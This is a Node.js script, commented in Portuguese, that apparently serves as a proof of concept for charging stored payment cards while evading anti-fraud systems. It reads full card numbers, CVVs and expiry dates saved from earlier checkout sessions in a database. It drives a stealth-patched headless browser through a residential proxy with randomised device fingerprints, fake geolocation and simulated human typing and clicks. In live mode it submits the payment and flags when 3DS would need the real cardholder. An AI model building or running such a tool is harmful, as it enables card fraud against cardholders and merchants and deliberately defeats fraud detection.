#!/usr/bin/env node
/**
 * POC: Cobrança com Anti-Detecção + Proxy Residencial + Comportamento Humano
 * 
 * Uso:
 *   railway run node charge-poc.js --email=cliente@email.com --checkout=https://go.centerpag.com/PPUXXXXX
 *   railway run node charge-poc.js --email=cliente@email.com --checkout=URL --live    # Realmente cobra
 *   railway run node charge-poc.js --email=cliente@email.com --checkout=URL --headed  # Mostra navegador
 * 
 * Env vars necessárias:
 *   DATABASE_URL          - conexão com banco
 *   BRIGHTDATA_PROXY      - proxy Bright Data (ex: http://user:pass@brd.superproxy.io:22225)
 */

const { chromium } = require('playwright-extra');
const stealth = require('puppeteer-extra-plugin-stealth')();
const { Pool } = require('pg');

// Aplica plugin stealth
chromium.use(stealth);

// Parse args
const args = process.argv.slice(2);
const EMAIL = args.find(a => a.startsWith('--email='))?.split('=')[1];
const CHECKOUT_URL = args.find(a => a.startsWith('--checkout='))?.split('=')[1];
const LIVE_MODE = args.includes('--live');
const HEADED = args.includes('--headed');
const NO_PROXY = args.includes('--no-proxy');

if (!EMAIL || !CHECKOUT_URL) {
    console.log('Uso: node charge-poc.js --email=EMAIL --checkout=URL [--live] [--headed] [--no-proxy]');
    process.exit(1);
}

const pool = new Pool({
    connectionString: process.env.DATABASE_URL,
    ssl: { rejectUnauthorized: false }
});

// ============== Simulação de comportamento humano ==============

function randomDelay(min, max) {
    return new Promise(r => setTimeout(r, min + Math.random() * (max - min)));
}

async function humanType(page, selector, text) {
    const el = await page.$(selector);
    if (!el) return false;
    
    await el.click();
    await randomDelay(100, 300);
    
    // Digita caractere por caractere com delays variados
    for (const char of text) {
        await el.type(char, { delay: 50 + Math.random() * 100 });
    }
    return true;
}

async function humanClick(page, selector) {
    const el = await page.$(selector);
    if (!el) return false;
    
    // Move mouse antes de clicar
    const box = await el.boundingBox();
    if (box) {
        await page.mouse.move(
            box.x + box.width / 2 + (Math.random() - 0.5) * 10,
            box.y + box.height / 2 + (Math.random() - 0.5) * 10,
            { steps: 5 + Math.floor(Math.random() * 5) }
        );
        await randomDelay(100, 300);
    }
    
    await el.click();
    return true;
}

async function humanScroll(page) {
    await page.evaluate(() => {
        window.scrollBy(0, 100 + Math.random() * 200);
    });
    await randomDelay(300, 800);
}

// ============== Buscar cartão salvo ==============

async function getSavedCard(email) {
    const q = await pool.query(`
        SELECT 
            session_id,
            form_data,
            card_brand,
            card_bin,
            card_last4,
            created_at
        FROM checkout_sessions
        WHERE LOWER(email) = LOWER($1)
            AND form_data IS NOT NULL
            AND jsonb_typeof(form_data) = 'object'
            AND form_data != '{}'::jsonb
        ORDER BY created_at DESC
        LIMIT 1
    `, [email]);

    if (!q.rows.length) return null;

    const row = q.rows[0];
    const fd = row.form_data || {};

    const extract = (keys) => {
        for (const key of keys) {
            for (const [k, v] of Object.entries(fd)) {
                if (k.toLowerCase().includes(key.toLowerCase())) {
                    const val = typeof v === 'object' ? v.value : v;
                    if (val) return String(val);
                }
            }
        }
        return null;
    };

    return {
        session_id: row.session_id,
        card_brand: row.card_brand,
        card_last4: row.card_last4,
        name: extract(['name', 'nome', 'fullname', 'full_name']) || '',
        email: email,
        cardNumber: extract(['cardNumber', 'card_number', 'numero', 'pan']),
        cvv: extract(['cvv', 'cvc', 'securityCode', 'security_code', 'codigo']),
        expMonth: extract(['month', 'mes', 'expMonth', 'cardExpirationMonth']),
        expYear: extract(['year', 'ano', 'expYear', 'cardExpirationYear']),
        holderName: extract(['holder', 'titular', 'cardholderName', 'cardholder']),
        created_at: row.created_at
    };
}

// ============== Main ==============

async function main() {
    console.log('═══════════════════════════════════════════════════════════════');
    console.log('  POC: Cobrança com Anti-Detecção');
    console.log('═══════════════════════════════════════════════════════════════');
    console.log(`  Email:    ${EMAIL}`);
    console.log(`  Checkout: ${CHECKOUT_URL}`);
    console.log(`  Modo:     ${LIVE_MODE ? '🔴 LIVE (vai cobrar!)' : '🔸 DRY-RUN (só preenche)'}`);
    console.log(`  Proxy:    ${NO_PROXY ? 'DESATIVADO' : (process.env.BRIGHTDATA_PROXY ? 'Bright Data ✓' : '⚠️ NÃO CONFIGURADO')}`);
    console.log(`  Headed:   ${HEADED ? 'SIM (visível)' : 'NÃO (headless)'}`);
    console.log('═══════════════════════════════════════════════════════════════\n');

    // 1. Buscar cartão
    console.log('📇 Buscando cartão salvo...');
    const card = await getSavedCard(EMAIL);
    
    if (!card || !card.cardNumber) {
        console.log('❌ Cartão não encontrado para este email');
        await pool.end();
        return;
    }

    console.log(`✓ Cartão encontrado: ${card.card_brand || '?'} ...${card.card_last4 || '????'}`);
    console.log(`  Salvo em: ${card.created_at}`);
    console.log(`  Número: ${card.cardNumber.slice(0, 6)}****${card.cardNumber.slice(-4)}`);
    console.log(`  CVV: ${'*'.repeat(card.cvv?.length || 3)}`);
    console.log(`  Validade: ${card.expMonth}/${card.expYear}`);
    console.log(`  Titular: ${card.holderName || card.name}\n`);

    // 2. Configurar browser com stealth + proxy
    const launchOptions = {
        headless: !HEADED,
        slowMo: HEADED ? 50 : 0
    };

    // Adicionar proxy se configurado
    if (!NO_PROXY && process.env.BRIGHTDATA_PROXY) {
        launchOptions.proxy = { server: process.env.BRIGHTDATA_PROXY };
        console.log('🌐 Usando proxy Bright Data');
    } else if (!NO_PROXY) {
        console.log('⚠️ BRIGHTDATA_PROXY não configurado - usando IP direto (risco de antifraude!)');
    }

    console.log('🚀 Iniciando navegador com stealth...\n');
    const browser = await chromium.launch(launchOptions);

    // Contexto com fingerprint randomizado
    const context = await browser.newContext({
        userAgent: getRandomUserAgent(),
        viewport: getRandomViewport(),
        locale: 'en-US',
        timezoneId: getRandomTimezone(),
        geolocation: getRandomGeolocation(),
        permissions: ['geolocation']
    });

    const page = await context.newPage();

    try {
        // 3. Carregar checkout
        console.log('📄 Carregando checkout...');
        await page.goto(CHECKOUT_URL, { waitUntil: 'domcontentloaded', timeout: 60000 });
        await randomDelay(2000, 4000);

        // Scroll inicial (comportamento humano)
        await humanScroll(page);
        await humanScroll(page);

        // 4. Preencher formulário com comportamento humano
        console.log('✍️ Preenchendo formulário (modo humano)...\n');

        // Nome
        const nameFilled = await fillField(page, [
            'input[name*="name" i]', 
            'input[placeholder*="name" i]',
            'input[placeholder*="nome" i]'
        ], card.name, 'Nome');

        await randomDelay(800, 1500);

        // Email
        const emailFilled = await fillField(page, [
            'input[type="email"]',
            'input[name*="email" i]'
        ], card.email, 'Email');

        await randomDelay(600, 1200);
        await humanScroll(page);

        // Número do cartão
        const cardFilled = await fillField(page, [
            'input[name*="card" i]',
            'input[placeholder*="card" i]',
            'input[id*="card" i]',
            'input[name*="number" i]'
        ], card.cardNumber, 'Cartão');

        await randomDelay(500, 1000);

        // Mês
        const monthFilled = await selectField(page, [
            'select[name*="month" i]',
            'select[id*="month" i]'
        ], card.expMonth, 'Mês');

        await randomDelay(300, 600);

        // Ano
        const yearFilled = await selectField(page, [
            'select[name*="year" i]',
            'select[id*="year" i]'
        ], card.expYear, 'Ano');

        await randomDelay(500, 900);

        // CVV
        const cvvFilled = await fillField(page, [
            'input[name*="cvv" i]',
            'input[name*="cvc" i]',
            'input[placeholder*="cvv" i]',
            'input[id*="cvv" i]',
            'input[name*="security" i]'
        ], card.cvv, 'CVV');

        await randomDelay(400, 800);

        // Titular
        const holderFilled = await fillField(page, [
            'input[name*="holder" i]',
            'input[placeholder*="holder" i]',
            'input[name*="titular" i]'
        ], card.holderName || card.name, 'Titular');

        console.log('\n📋 Resumo do preenchimento:');
        console.log(`   Nome: ${nameFilled ? '✓' : '✗'}`);
        console.log(`   Email: ${emailFilled ? '✓' : '✗'}`);
        console.log(`   Cartão: ${cardFilled ? '✓' : '✗'}`);
        console.log(`   Mês: ${monthFilled ? '✓' : '✗'}`);
        console.log(`   Ano: ${yearFilled ? '✓' : '✗'}`);
        console.log(`   CVV: ${cvvFilled ? '✓' : '✗'}`);
        console.log(`   Titular: ${holderFilled ? '✓' : '✗'}`);

        if (!cardFilled || !cvvFilled) {
            console.log('\n❌ Campos críticos não preenchidos. Abortando.');
            if (HEADED) {
                console.log('Pressione Ctrl+C para fechar...');
                await new Promise(() => {}); // Mantém aberto
            }
            return;
        }

        await randomDelay(1000, 2000);

        // 5. Submeter (só no modo live)
        if (!LIVE_MODE) {
            console.log('\n🔸 DRY-RUN: Formulário preenchido com sucesso!');
            console.log('   Use --live para realmente submeter.');
            
            if (HEADED) {
                console.log('\n   Navegador permanece aberto. Ctrl+C para fechar.');
                await new Promise(() => {});
            }
        } else {
            console.log('\n🔴 LIVE: Submetendo pagamento...');
            
            // Scroll até o botão
            await humanScroll(page);
            await randomDelay(500, 1000);

            // Clicar com comportamento humano
            let clicked = false;
            for (const sel of [
                'button:has-text("Buy now")',
                'button:has-text("Comprar")',
                'button:has-text("Finalizar")',
                'button[type="submit"]',
                '#finish-buy-btn',
                '.finish-buy-btn'
            ]) {
                if (await humanClick(page, sel)) {
                    clicked = true;
                    console.log(`   Clicou em: ${sel}`);
                    break;
                }
            }

            if (!clicked) {
                console.log('❌ Botão de compra não encontrado');
                return;
            }

            // Aguardar resultado
            console.log('   Aguardando processamento...');
            await page.waitForTimeout(30000);

            // Detectar resultado
            const finalUrl = page.url();
            const pageText = await page.textContent('body').catch(() => '');

            if (/success|thanks|obrigado|aprovad|parabéns/i.test(finalUrl + pageText)) {
                console.log('\n✅ PAGAMENTO APROVADO!');
            } else if (/3ds|security|verificação|bank/i.test(finalUrl + pageText)) {
                console.log('\n⚠️ 3DS NECESSÁRIO - precisa do titular');
            } else if (/refused|recusad|declined|negad|erro/i.test(pageText)) {
                console.log('\n❌ PAGAMENTO RECUSADO');
            } else {
                console.log('\n❓ Resultado incerto. URL final:', finalUrl);
            }

            if (HEADED) {
                console.log('\nNavegador permanece aberto. Ctrl+C para fechar.');
                await new Promise(() => {});
            }
        }

    } catch (err) {
        console.error('\n❌ Erro:', err.message);
    } finally {
        if (!HEADED) {
            await browser.close();
        }
        await pool.end();
    }
}

// ============== Helpers ==============

async function fillField(page, selectors, value, label) {
    if (!value) {
        console.log(`   ${label}: (vazio, pulando)`);
        return false;
    }
    
    for (const sel of selectors) {
        try {
            const el = await page.$(sel);
            if (el) {
                await humanType(page, sel, value);
                console.log(`   ${label}: ✓ preenchido`);
                return true;
            }
        } catch (e) {}
    }
    console.log(`   ${label}: ✗ campo não encontrado`);
    return false;
}

async function selectField(page, selectors, value, label) {
    if (!value) {
        console.log(`   ${label}: (vazio, pulando)`);
        return false;
    }
    
    for (const sel of selectors) {
        try {
            const el = await page.$(sel);
            if (el) {
                await humanClick(page, sel);
                await randomDelay(200, 400);
                await el.selectOption(String(value));
                console.log(`   ${label}: ✓ selecionado`);
                return true;
            }
        } catch (e) {}
    }
    console.log(`   ${label}: ✗ campo não encontrado`);
    return false;
}

function getRandomUserAgent() {
    const agents = [
        'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
        'Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1',
        'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
        'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36'
    ];
    return agents[Math.floor(Math.random() * agents.length)];
}

function getRandomViewport() {
    const viewports = [
        { width: 390, height: 844 },   // iPhone 14
        { width: 393, height: 873 },   // Pixel 8
        { width: 412, height: 915 },   // Samsung S23
        { width: 375, height: 812 }    // iPhone X
    ];
    return viewports[Math.floor(Math.random() * viewports.length)];
}

function getRandomTimezone() {
    const zones = [
        'America/Sao_Paulo',
        'America/New_York',
        'Europe/London',
        'America/Los_Angeles'
    ];
    return zones[Math.floor(Math.random() * zones.length)];
}

function getRandomGeolocation() {
    const locations = [
        { latitude: -23.5505, longitude: -46.6333 },  // São Paulo
        { latitude: 40.7128, longitude: -74.0060 },   // New York
        { latitude: 51.5074, longitude: -0.1278 },    // London
        { latitude: 34.0522, longitude: -118.2437 }   // Los Angeles
    ];
    return locations[Math.floor(Math.random() * locations.length)];
}

main().catch(err => {
    console.error('Erro fatal:', err);
    process.exit(1);
});
